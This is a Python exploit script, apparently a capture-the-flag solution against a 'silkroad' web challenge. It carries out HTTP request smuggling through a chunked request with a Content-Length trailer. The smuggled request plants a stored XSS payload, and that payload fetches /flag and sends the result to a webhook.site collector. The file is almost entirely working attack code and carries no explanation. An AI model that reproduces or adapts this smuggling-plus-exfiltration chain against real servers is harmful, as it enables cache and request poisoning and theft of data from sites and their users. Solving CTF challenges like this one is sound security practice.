import socket
import ssl
import json
import time
from urllib.parse import urlparse

BASE = "https://silkroad-380cdc0cb3c35075.challsa.nitectf.com/"

url = urlparse(BASE)
TARGET = url.hostname
PORT = url.port or 443


def raw_request(data, timeout=5):
    raw_sock = socket.socket()
    raw_sock.settimeout(timeout)

    ctx = ssl.create_default_context()
    s = ctx.wrap_socket(raw_sock, server_hostname=TARGET)

    s.connect((TARGET, PORT))
    s.sendall(data)

    resp = b""
    try:
        while True:
            chunk = s.recv(8192)
            if not chunk:
                break
            resp += chunk
    except socket.timeout:
        pass

    s.close()
    return resp


def parse_http(resp):
    if b"\r\n\r\n" not in resp:
        return b"HTTP/1.1 ??? NO_HEADERS", {}, resp

    header_block, body = resp.split(b"\r\n\r\n", 1)
    lines = header_block.split(b"\r\n")
    headers = {}

    for line in lines[1:]:
        if b":" in line:
            k, v = line.split(b":", 1)
            headers[k.strip().lower()] = v.strip()

    return lines[0], headers, body


def create_document():
    body = json.dumps({"title": "t", "content": "c"}).encode()

    resp = raw_request(
        b"POST /upload HTTP/1.1\r\nHost: " + TARGET.encode() + b"\r\n"
        b"Content-Type: application/json\r\n"
        b"Content-Length: " + str(len(body)).encode() +
        b"\r\nConnection: close\r\n\r\n" + body
    )

    _, _, rbody = parse_http(resp)
    return json.loads(rbody)["ticket"]


def exploit():
    ticket = create_document()

    smuggled_b = (
        b"POST /preview HTTP/1.1\r\n"
        b"Host: " + TARGET.encode() + b"\r\n"
        b"Content-Type: text/html\r\n"
        b"Content-Length: " + str(len(XSS_PAYLOAD)).encode() + b"\r\n"
        b"\r\n" +
        XSS_PAYLOAD
    )

    chunk_hex = format(len(smuggled_b), "x").encode()

    poisoning_request = (
        b"POST /upload HTTP/1.1\r\n"
        b"Host: " + TARGET.encode() + b"\r\n"
        b"Content-Type: application/json\r\n"
        b"Transfer-Encoding: chunked\r\n"
        b"Trailer: Content-Length\r\n"
        b"\r\n"
        + chunk_hex + b"\r\n"
        + smuggled_b + b"\r\n"
        + b"0\r\n"
        b"Content-Length: 0\r\n"
        b"\r\n"
    )

    resp = raw_request(poisoning_request)
    status, _, body = parse_http(resp)

    time.sleep(0.3)

    resp = raw_request(
        b"GET /view/" + ticket.encode() +
        b" HTTP/1.1\r\nHost: " + TARGET.encode() + b"\r\nConnection: close\r\n\r\n"
    )

    status, hdrs, body = parse_http(resp)

    resp = raw_request(
        b"POST /audit/" + ticket.encode() +
        b" HTTP/1.1\r\nHost: " + TARGET.encode() + b"\r\n"
        b"Content-Length: 0\r\nConnection: close\r\n\r\n"
    )

    _, _, body = parse_http(resp)


XSS_PAYLOAD = b'<script>fetch("/flag").then(r=>r.text()).then(f=>fetch("https://webhook.site/<id>?f="+encodeURIComponent(f)))</script>'


if __name__ == "__main__":
    exploit()